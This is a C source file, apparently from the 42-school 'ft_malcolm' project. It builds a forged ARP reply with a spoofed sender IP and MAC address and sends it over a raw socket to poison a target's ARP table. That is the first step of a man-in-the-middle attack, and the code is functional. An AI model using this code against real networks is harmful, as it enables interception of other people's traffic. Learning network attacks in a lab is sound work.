/* ************************************************************************** */
/*                                                                            */
/*   reply.c : fabrication et envoi d'une unique ARP reply usurpee            */
/*                                                                            */
/* ************************************************************************** */

#include "ft_malcolm.h"

static void	build_packet(t_config *cfg, struct arp_packet *pkt)
{
	ft_memset(pkt, 0, sizeof(*pkt));
	ft_memcpy(pkt->eth_dst, cfg->tgt_mac, MAC_LEN);
	ft_memcpy(pkt->eth_src, cfg->src_mac, MAC_LEN);
	pkt->eth_type = htons(ETH_P_ARP);
	pkt->htype = htons(HTYPE_ETHER);
	pkt->ptype = htons(ETH_P_IP);
	pkt->hlen = MAC_LEN;
	pkt->plen = IPV4_LEN;
	pkt->opcode = htons(ARP_REPLY);
	ft_memcpy(pkt->sender_mac, cfg->src_mac, MAC_LEN);
	ft_memcpy(pkt->sender_ip, cfg->src_ip, IPV4_LEN);
	ft_memcpy(pkt->target_mac, cfg->tgt_mac, MAC_LEN);
	ft_memcpy(pkt->target_ip, cfg->tgt_ip, IPV4_LEN);
}

static void	build_dest(t_config *cfg, struct sockaddr_ll *sll)
{
	ft_memset(sll, 0, sizeof(*sll));
	sll->sll_family = AF_PACKET;
	sll->sll_protocol = htons(ETH_P_ARP);
	sll->sll_ifindex = cfg->ifindex;
	sll->sll_halen = MAC_LEN;
	ft_memcpy(sll->sll_addr, cfg->tgt_mac, MAC_LEN);
}

int	send_arp_reply(t_config *cfg)
{
	struct arp_packet	pkt;
	struct sockaddr_ll	sll;
	ssize_t				sent;

	build_packet(cfg, &pkt);
	build_dest(cfg, &sll);
	printf("Now sending an ARP reply to the target address with spoofed"
		" source, please wait...\n");
	sent = sendto(cfg->sock, &pkt, sizeof(pkt), 0,
			(struct sockaddr *)&sll, sizeof(sll));
	if (sent < 0)
		return (fprintf(stderr, "ft_malcolm: sendto: %s\n",
				strerror(errno)), -1);
	if (cfg->verbose)
		print_packet_verbose("sent ARP reply", &pkt);
	printf("Sent an ARP reply packet, you may now check the arp table on"
		" the target.\n");
	return (0);
}
